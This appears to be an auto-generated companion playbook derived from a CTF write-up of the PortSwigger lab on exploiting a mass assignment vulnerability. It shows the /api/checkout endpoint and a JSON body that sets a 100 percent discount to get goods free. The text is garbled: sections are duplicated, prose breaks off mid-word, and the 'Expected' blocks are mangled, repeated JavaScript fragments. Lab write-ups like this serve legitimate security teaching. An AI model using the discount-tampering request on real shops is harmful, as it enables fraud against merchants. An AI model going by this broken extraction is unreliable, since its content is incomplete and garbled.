# Exploiting a mass assignment vulnerability

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CC1AD8BDD422F889`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/API-Testing/API-3/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/API-Testing/API-3/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting a mass assignment vulnerability! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting a mass assignment vulnerability! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting a mass assignment vulnerability and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation

## Tools

burpsuite, file

## Phases

### enumeration: Enumeration

Home page: In here, we can purchase some products. Let's login as user wiener! After playing around at the web application, an API endpoint can be discovered. First, go to a product's detail page by clicking the "View details" button: Then, add the product into our cart: Next, go to our cart: In here, we can view the page source by hitting Ctrl + U, and we should see the following HTML elements: In the inline JavaScript code, we can see that an API endpoint is at /api/checkout: In the loaded Jav

```javascript
const getApiEndpoint = () => '/api/checkout';
```

**Expected:** [...]

    const getApiEndpoint = () => '/api/checkout';
    const buildProductRow = (id, name, price, quantity) => `        

    ${name}

${price}

    
        
        
        
        -
    
    ${quantity}
    
        
        
        
        +
    

     {
    fetch(
        getApiEndpoint(),
        {
            method: 'GET'
        }
    )
        .then(res => res.json())
        .then(order => { cachedOrder = g

### enumeration: Enumeration (command 2)

Home page: In here, we can purchase some products. Let's login as user wiener! After playing around at the web application, an API endpoint can be discovered. First, go to a product's detail page by clicking the "View details" button: Then, add the product into our cart: Next, go to our cart: In here, we can view the page source by hitting Ctrl + U, and we should see the following HTML elements: In the inline JavaScript code, we can see that an API endpoint is at /api/checkout: In the loaded Jav

Documented artifact:
{
    "chosen_discount":
    {
        "percentage": 0
    },
    "chosen_products":
    [
        {
            "product_id": "1",
            "name": "Lightweight \"l33t\" Leather Jacket",
            "quantity": 1,
            "item_price": 133700
        }
    ]
}

**Expected:** [...]

    const getApiEndpoint = () => '/api/checkout';
    const buildProductRow = (id, name, price, quantity) => `        

    ${name}

${price}

    
        
        
        
        -
    
    ${quantity}
    
        
        
        
        +
    

     {
    fetch(
        getApiEndpoint(),
        {
            method: 'GET'
        }
    )
        .then(res => res.json())
        .then(order => { cachedOrder = g

### exploitation: Exploitation

Hmm... Maybe we can apply a non-existence discount via exploiting the mass assignment vulnerability? Mass assignment (also known as auto-binding) can inadvertently create hidden parameters. It occurs when software frameworks automatically bind request parameters to fields on an internal object. Mass assignment may therefore result in the application supporting parameters that were never intended to be processed by the developer. Armed with the above information, we can construct the following JS

Documented artifact:
{
    "chosen_discount":
    {
        "percentage": 100
    },
    "chosen_products":
    [
        {
            "product_id": "1",
            "quantity": 1
        }
    ]
}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/API-Testing/API-3/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/API-Testing/API-3/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
